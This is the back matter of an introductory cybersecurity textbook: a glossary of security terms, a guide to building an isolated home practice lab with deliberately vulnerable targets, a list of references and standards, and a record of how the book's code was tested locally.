**ARP** — Address Resolution Protocol, which maps IPv4 addresses to MAC addresses on a local network; spoofing it enables interception.

**ASLR** — Address space layout randomisation: placing code and data at unpredictable memory addresses to frustrate exploits.

**Asymmetric cryptography** — Cryptography using a key pair: a public key that can be shared and a private key that must be kept secret.

**ATT&CK** — MITRE’s knowledge base of adversary tactics, techniques and procedures observed in real attacks.

**Attack surface** — Everything an attacker could try to interact with: services, interfaces, people, suppliers.

**BEC** — Business email compromise: fraud using a real or impersonated business email account, usually to redirect payments.

**Botnet** — A network of compromised devices controlled by one operator.

**CA** — Certificate authority: an organisation that signs certificates binding public keys to identities.

**CIA triad** — Confidentiality, integrity and availability, the three core properties security protects.

**CIDR** — Classless inter-domain routing notation for networks, such as 192.168.1.0/24.

**CIS Controls** — A prioritised set of safeguards from the Center for Internet Security; version 8.1 has 18 controls.

**CSPM** — Cloud security posture management: tools that continuously check cloud configurations against policy.

**CSRF** — Cross-site request forgery: tricking a logged-in user’s browser into sending an unwanted request.

**CVD** — Coordinated vulnerability disclosure: reporting a flaw privately and giving the owner time to fix it before publication.

**CVE** — Common Vulnerabilities and Exposures: a public identifier for a specific vulnerability.

**CVSS** — Common Vulnerability Scoring System: a 0–10 severity score for vulnerabilities.

**DDoS** — Distributed denial of service: overwhelming a service with traffic from many sources.

**Defence in depth** — Layering independent controls so that one failure does not lead to compromise.

**DKIM** — DomainKeys Identified Mail: a cryptographic signature on email from the signing domain.

**DLP** — Data loss prevention: tools and processes that detect and block sensitive data leaving the organisation.

**DMARC** — Domain-based Message Authentication, Reporting and Conformance: a policy tying SPF and DKIM to the visible From domain.

**DNS** — Domain Name System: translates names into IP addresses and other records.

**EDR** — Endpoint detection and response: agents that record endpoint activity, detect malicious behaviour and allow response actions.

**Envelope encryption** — Encrypting data with a data key, then encrypting that data key with a master key held in a key management service.

**EPSS** — Exploit Prediction Scoring System: the estimated probability that a vulnerability will be exploited in the next 30 days.

**Exploit** — Code or a technique that takes advantage of a vulnerability.

**FIDO2** — Standards (WebAuthn and CTAP) for phishing-resistant authentication with public-key credentials, including passkeys.

**FIM** — File integrity monitoring: detecting changes to important files by comparing hashes or attributes against a baseline.

**Firewall** — A device or software that allows or blocks traffic according to rules.

**Hash function** — A function producing a fixed-size digest from any input, designed so that collisions and preimages are infeasible to find.

**HMAC** — Hash-based message authentication code: a keyed hash proving integrity and authenticity.

**IAM** — Identity and access management: the policies and systems controlling who can access what.

**IDOR** — Insecure direct object reference: accessing another user’s data by changing an identifier the server does not check.

**Incident** — An event that actually or potentially harms the confidentiality, integrity or availability of systems or data.

**Indicator of compromise (IOC)** — An artefact such as a hash, IP address or domain associated with malicious activity.

**ISMS** — Information security management system: the managed set of policies and processes certified under ISO/IEC 27001.

**JWT** — JSON Web Token: a signed token carrying claims, widely used for API authentication.

**KDF** — Key derivation function, such as Argon2id or PBKDF2, which turns a password into a key or a slow-to-crack hash.

**KEV** — CISA’s Known Exploited Vulnerabilities catalogue.

**Kill chain** — Lockheed Martin’s seven-stage model of an intrusion, from reconnaissance to actions on objectives.

**Lateral movement** — An attacker moving from one compromised system to others in the same environment.

**Least privilege** — Giving each user and process only the access it needs, for only as long as it needs it.

**Malware** — Malicious software, including viruses, worms, trojans, ransomware, infostealers and wipers.

**MFA** — Multi-factor authentication: requiring two or more different kinds of evidence of identity.

**MITM** — Machine-in-the-middle (or man-in-the-middle): an attacker intercepting and possibly altering traffic between two parties.

**NAT** — Network address translation: rewriting addresses as traffic crosses a router, typically so many private addresses share one public address.

**NIST CSF** — The NIST Cybersecurity Framework; version 2.0 has six functions: Govern, Identify, Protect, Detect, Respond, Recover.

**Nonce** — A number used once; reusing a nonce with the same key breaks many encryption modes, including GCM.

**OWASP** — The Open Worldwide Application Security Project, publisher of the Top 10 web application risks.

**PAM** — Privileged access management: controls on administrator accounts such as vaulting, just-in-time access and session recording.

**Passkey** — A FIDO2 credential stored on a device or synced by a password manager, used instead of a password and resistant to phishing.

**Patch** — A software update that fixes a vulnerability or bug.

**Phishing** — Deceptive messages that trick people into revealing credentials, running malware or making payments.

**PKI** — Public key infrastructure: the CAs, certificates and processes that make public keys trustworthy.

**Post-quantum cryptography (PQC)** — Algorithms believed secure against quantum computers, such as ML-KEM (FIPS 203) and ML-DSA (FIPS 204).

**Ransomware** — Malware that encrypts data and demands payment, often combined with data theft and extortion.

**RBAC** — Role-based access control: permissions granted to roles, and roles assigned to users.

**Risk** — The combination of the likelihood of a threat exploiting a vulnerability and the impact if it does.

**RPO / RTO** — Recovery point objective (how much data loss is tolerable) and recovery time objective (how long an outage is tolerable).

**Salt** — A random value stored with a password hash so that identical passwords produce different hashes.

**SBOM** — Software bill of materials: a list of the components and versions inside a piece of software.

**Segmentation** — Dividing a network into zones with controlled traffic between them.

**SIEM** — Security information and event management: a platform that collects, stores, searches and correlates logs.

**Sigma** — A generic, vendor-neutral format for writing log detection rules.

**SOAR** — Security orchestration, automation and response: platforms that run playbooks automating investigation and response.

**SOC** — Security operations centre: the team that monitors, triages and responds to alerts.

**Social engineering** — Manipulating people into weakening security, using levers such as authority, urgency and fear.

**SPF** — Sender Policy Framework: a DNS record listing the servers allowed to send email for a domain.

**SQL injection** — Inserting attacker-controlled input into a database query so that it is executed as code.

**SSRF** — Server-side request forgery: making a server send requests to destinations the attacker chooses, often internal ones.

**STRIDE** — A threat-modelling mnemonic: spoofing, tampering, repudiation, information disclosure, denial of service, elevation of privilege.

**Supply-chain attack** — Compromising a target through a supplier, dependency or update mechanism it trusts.

**Symmetric cryptography** — Cryptography in which the same secret key encrypts and decrypts.

**TCP** — Transmission Control Protocol: reliable, ordered, connection-oriented transport, set up with a three-way handshake.

**Threat** — Anything that could cause harm by exploiting a vulnerability: an actor, an event or a circumstance.

**Threat model** — A structured description of what you are protecting, from whom, how it could be attacked and what you will do about it.

**TLS** — Transport Layer Security: the protocol that encrypts and authenticates connections such as HTTPS; version 1.3 is current.

**TOTP** — Time-based one-time password (RFC 6238): six-digit codes computed from a shared secret and the current time.

**Vulnerability** — A weakness that a threat could exploit.

**XSS** — Cross-site scripting: injecting script into a page so that it runs in other users’ browsers.

**Zero-day** — A vulnerability exploited before a fix is available.

**Zero trust** — An architecture in which no request is trusted because of network location; every access is authenticated, authorised and continuously evaluated.

## Appendix C: Building a safe practice lab

Everything in this book’s hands-on sections runs on your own computer against 127.0.0.1. When you want to go further, build a lab you own and that cannot harm anyone else.

### What you need

- A computer with at least 16 GB of memory and 100 GB of free disk space; 32 GB makes running several virtual machines comfortable.
- A hypervisor: VirtualBox (free, Windows, macOS and Linux), VMware Workstation Pro (free for personal use since 2024), UTM on Apple silicon Macs, or KVM with virt-manager on Linux.
- Docker or Podman, for running single applications in containers.
- Python 3.12 or newer, with a virtual environment per project (`python3 -m venv .venv`).

### A starter layout

1. **Attacker / analyst machine:** a Linux virtual machine (Ubuntu, Debian or a security distribution such as Kali Linux) with Wireshark, nmap and Python.
2. **Target machines:** deliberately vulnerable systems that exist for practice. Good choices are OWASP Juice Shop (a modern vulnerable web shop, runs as a container), DVWA (Damn Vulnerable Web Application), and Metasploitable 2 or 3 (vulnerable operating systems). For defensive practice, a Windows evaluation virtual machine and a free SIEM such as Wazuh or Elastic Security let you generate and analyse realistic logs.
3. **Network:** put the attacker and targets on a host-only or internal network in the hypervisor, so they can reach each other but not your home network or the internet. Never expose vulnerable machines to the internet: they will be compromised by automated scanners within hours.

Run Juice Shop bound to your own machine only:

```bash
docker run --rm -p 127.0.0.1:3000:3000 bkimminich/juice-shop
```

Then open `http://127.0.0.1:3000`. The `127.0.0.1:` prefix matters: without it, Docker publishes the port on every network interface.

### Lab rules

- Only test systems you own or have written permission to test. Your lab is yours; your employer’s network, your school’s Wi-Fi and a website you use are not.
- Take a snapshot of each virtual machine before you start, so you can roll back.
- Do not reuse real passwords, real personal data or company data in the lab.
- Download vulnerable images and tools only from their official project pages.
- Shut targets down when you are finished.

### Legal practice platforms

Online platforms provide hosted, legal targets: TryHackMe and Hack The Box (guided rooms and machines), PortSwigger Web Security Academy (free, excellent web security labs), OverTheWire (command-line wargames), picoCTF (beginner capture-the-flag challenges) and CyberDefenders or Blue Team Labs Online (defensive investigations). Each has its own rules of engagement; read and follow them.

## Appendix D: References and further reading

These are the sources used for facts and figures in this book, all checked in December 2026, followed by recommended reading.

### Reports and statistics

- Verizon, *2026 Data Breach Investigations Report*. https://www.verizon.com/business/resources/reports/dbir/
- IBM and Ponemon Institute, *Cost of a Data Breach Report 2026* (IBM newsroom announcement). https://newsroom.ibm.com/
- ISC2, *2026 Cybersecurity Workforce Study*. https://www.isc2.org/research

### Standards and frameworks

- NIST, *Cybersecurity Framework (CSF) 2.0*, NIST CSWP 29, February 2024. https://www.nist.gov/cyberframework
- NIST, *SP 800-63B-4: Digital Identity Guidelines, Authentication and Authenticator Management*, July 2025. https://pages.nist.gov/800-63-4/
- NIST, *SP 800-61r3: Incident Response Recommendations and Considerations for Cybersecurity Risk Management*, April 2025. https://csrc.nist.gov/pubs/sp/800/61/r3/final
- NIST, FIPS 203, 204 and 205 (post-quantum standards), published 13 August 2024. https://csrc.nist.gov/projects/post-quantum-cryptography
- ISO/IEC 27001:2022, *Information security management systems — Requirements*. https://www.iso.org/standard/27001
- Center for Internet Security, *CIS Critical Security Controls v8.1*. https://www.cisecurity.org/controls
- OWASP, *OWASP Top 10:2025*. https://owasp.org/Top10/
- MITRE, *ATT&CK Enterprise Matrix*. https://attack.mitre.org/
- FIRST, *CVSS* and *EPSS*. https://www.first.org/cvss/ and https://www.first.org/epss/
- CISA, *Known Exploited Vulnerabilities Catalog*. https://www.cisa.gov/known-exploited-vulnerabilities-catalog
- CA/Browser Forum, Ballot SC081v3 (certificate validity reduction). https://cabforum.org/

### Protocols (IETF RFCs)

- RFC 8446, *The Transport Layer Security (TLS) Protocol Version 1.3*.
- RFC 6238, *TOTP: Time-Based One-Time Password Algorithm*.
- RFC 2104, *HMAC: Keyed-Hashing for Message Authentication*.
- RFC 7519, *JSON Web Token (JWT)*.
- RFC 9116, *A File Format to Aid in Security Vulnerability Disclosure* (security.txt).
- RFC 7208 (SPF), RFC 6376 (DKIM) and RFC 7489 (DMARC).

All are available at https://www.rfc-editor.org/.

### Law and regulation

- European Commission, *Cyber Resilience Act*. https://digital-strategy.ec.europa.eu/en/policies/cyber-resilience-act
- Regulation (EU) 2016/679, *General Data Protection Regulation*. https://eur-lex.europa.eu/eli/reg/2016/679/oj
- Directive (EU) 2022/2555, *NIS2 Directive*, and Regulation (EU) 2022/2554, *Digital Operational Resilience Act (DORA)*, on EUR-Lex.
- US Securities and Exchange Commission, *Cybersecurity Risk Management, Strategy, Governance, and Incident Disclosure* final rule (2023). https://www.sec.gov/

### Certifications

- CompTIA, *Security+* exam objectives (SY0-801). https://www.comptia.org/certifications/security
- ISC2 (CC, CISSP) and ISACA (CISM, CISA) certification pages: https://www.isc2.org/ and https://www.isaca.org/

### Classic papers and books

- J. H. Saltzer and M. D. Schroeder, “The Protection of Information in Computer Systems”, *Proceedings of the IEEE*, 1975.
- E. M. Hutchins, M. J. Cloppert and R. M. Amin, “Intelligence-Driven Computer Network Defense Informed by Analysis of Adversary Campaigns and Intrusion Kill Chains”, Lockheed Martin, 2011.
- D. Bianco, “The Pyramid of Pain”, 2013.
- Ross Anderson, *Security Engineering*, 3rd edition, Wiley, 2020 (free chapters online).
- Adam Shostack, *Threat Modeling: Designing for Security*, Wiley, 2014.
- Jean-Philippe Aumasson, *Serious Cryptography*, 2nd edition, No Starch Press, 2024.
- The Python `cryptography` library documentation. https://cryptography.io/

## Appendix E: Testing record

Every command and program in this book was run before publication, and the outputs shown are copied from those runs.

### Environment

- Ubuntu 24.04 LTS (Linux, x86-64)
- Python 3.13.18 in a virtual environment
- `cryptography` 50.0.1 and `argon2-cffi` 25.1.0
- OpenSSL 3.0.13
- Docker 29.10.2
- nftables, run inside an isolated network namespace

### What was run

- Chapter 3: subnet calculator, local port checker and listener, and the nftables ruleset (syntax-checked with `nft -c` and loaded inside an unprivileged network namespace, so the test machine’s own firewall was untouched).
- Chapter 4: hashing, password hashing with Argon2id, AES-GCM, the ECB pattern demonstration, HMAC, Ed25519 signatures, X25519 key exchange, randomness, envelope encryption, and a private CA built with OpenSSL.
- Chapter 5: password entropy estimates, TOTP (checked against the RFC 6238 test vectors), JWT signing and verification, the k-anonymity hash prefix lookup (prefix computed locally), and RBAC checks.
- Chapter 6: the failed-login log analyser and the file integrity monitor.
- Chapter 7: vulnerable and fixed versions of the SQL injection, XSS escaping, IDOR, SSRF and path traversal examples, and the security-headers server, all on 127.0.0.1.
- Chapter 8: the IAM policy linter, the secrets scanner, and a hardened container built and run with Docker.
- Chapters 9 to 12: the attack timeline, phishing email checker, risk register and password-spray detector.
- Appendix A: every solution program, with the outputs shown.
- Appendix C: the OWASP Juice Shop container, started with the command shown and reached at `http://127.0.0.1:3000` (published on 127.0.0.1 only).

### What was not run, and why

- No request was sent to the Have I Been Pwned API; Section 5.3’s example computes the hash prefix locally and shows what would be sent.
- TOTP codes for the current time differ on every run; the book checks its code against the fixed RFC 6238 test times instead.
- Cloud IAM policies were checked with the book’s own linter on local JSON files, not deployed to real cloud accounts; cloud services named in Chapter 8 are described from their providers’ documentation.
- Windows and macOS features (for example Windows event logs, BitLocker and FileVault) are described, not demonstrated, because the test machine runs Linux.
- Nothing was ever run against a system other than the test machine itself.
